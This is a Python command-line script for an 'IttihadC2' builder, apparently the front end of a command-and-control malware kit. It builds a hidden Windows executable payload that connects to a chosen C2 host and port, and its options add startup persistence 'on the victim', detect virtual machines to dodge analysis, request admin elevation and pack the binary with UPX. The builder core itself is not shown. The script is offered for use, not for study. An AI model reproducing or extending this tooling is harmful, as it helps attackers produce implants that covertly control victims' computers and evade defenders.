import argparse
import config
import builder_core


def main():
    ap = argparse.ArgumentParser(description="IttihadC2 builder (PyInstaller hidden exe)")
    ap.add_argument("--host", default=config.HOST)
    ap.add_argument("--port", type=int, default=config.PORT)
    ap.add_argument("--url", default="", help="runtime config URL returning host:port")
    ap.add_argument("--delay", type=float, default=0.0)
    ap.add_argument("--fortify", "--add-startup", dest="fortify", action="store_true",
                    help="install persistence (startup) on the victim")
    ap.add_argument("--anti-vm", action="store_true", help="exit silently when a VM is detected")
    ap.add_argument("--name", default="IttihadPayload")
    ap.add_argument("--out", default=None)
    ap.add_argument("--icon", default=None)
    ap.add_argument("--uac-admin", action="store_true")
    ap.add_argument("--upx", action="store_true")
    args = ap.parse_args()
    res = builder_core.build(args.host, args.port, args.delay, args.fortify, args.name, args.out,
                             progress=lambda m: print(f"[*] {m}"), icon=args.icon,
                             uac_admin=args.uac_admin, upx=args.upx, config_url=args.url,
                             anti_vm=args.anti_vm)
    print(f"[+] built {res['path']} ({res['size']} bytes) -> {res['host']}:{res['port']} "
          f"delay={res['delay']} startup={res['fortify']} anti_vm={res['anti_vm']} uac={res['uac_admin']}")


if __name__ == "__main__":
    main()
